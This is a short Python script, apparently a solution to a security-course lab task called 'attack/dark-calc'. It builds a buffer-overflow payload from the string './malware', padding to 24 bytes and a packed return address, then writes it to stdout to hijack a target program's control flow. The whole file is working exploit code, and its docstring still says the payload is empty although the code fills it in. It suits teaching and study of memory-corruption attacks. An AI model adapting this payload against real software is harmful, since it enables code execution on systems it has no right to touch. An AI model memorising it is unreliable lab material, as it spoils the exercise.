#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""

import sys
import struct

payload  = b"./malware\x00"       
payload += b"A" * (24 - len(payload)) 
payload += struct.pack("<Q", 0x401a6b)

sys.stdout.buffer.write(payload + b"\n")